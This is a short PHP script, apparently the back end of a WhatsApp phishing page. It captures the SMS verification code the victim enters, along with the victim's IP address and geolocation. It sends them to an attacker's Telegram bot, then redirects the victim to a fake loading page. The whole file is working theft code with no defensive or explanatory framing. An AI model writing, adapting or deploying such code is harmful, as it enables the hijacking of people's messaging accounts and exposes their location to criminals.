<?php
include 'tlg.php'; // aquí defines $token y $chat_id

// ===== Función confiable para capturar la IP real =====
function getUserIP() {
    if (!empty($_SERVER['HTTP_CF_CONNECTING_IP'])) {
        return $_SERVER['HTTP_CF_CONNECTING_IP']; // Si usas Cloudflare
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($ips[0]);
    } elseif (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        return $_SERVER['HTTP_CLIENT_IP'];
    }
    return $_SERVER['REMOTE_ADDR'];
}

$ip = getUserIP();

// ===== Obtener geolocalización con la IP real =====
$detalles = @json_decode(file_get_contents("http://ip-api.com/json/$ip?fields=status,country,regionName,city,isp,query"), true);

$ciudad = $detalles["city"] ?? 'No detectada';
$pais   = $detalles["country"] ?? 'No detectado';
$region = $detalles["regionName"] ?? 'No detectada';

// ===== Datos del formulario =====
$auth = $_POST['auth'] ?? 'No ingresado';

// ===== Mensaje a enviar =====
$mensaje  = "💲 <b>Whatsapp</b>\n";
$mensaje .= "🔑 CODIGO DE SMS INGRESA ESTE : <code>$auth</code>\n\n";
$mensaje .= "🌐 IP: <code>$ip</code>\n";
$mensaje .= "📍 Ciudad: <b>$ciudad</b>\n";
$mensaje .= "🗺️ Región: <b>$region</b>\n";
$mensaje .= "🌎 País IP: <b>$pais</b>";

// ===== Enviar a Telegram =====
file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query([
  'chat_id' => $chat_id,
  'text' => $mensaje,
  'parse_mode' => 'HTML'
]));

// ===== Redirigir después =====
header("Location: cargando3.html");
exit;
?>
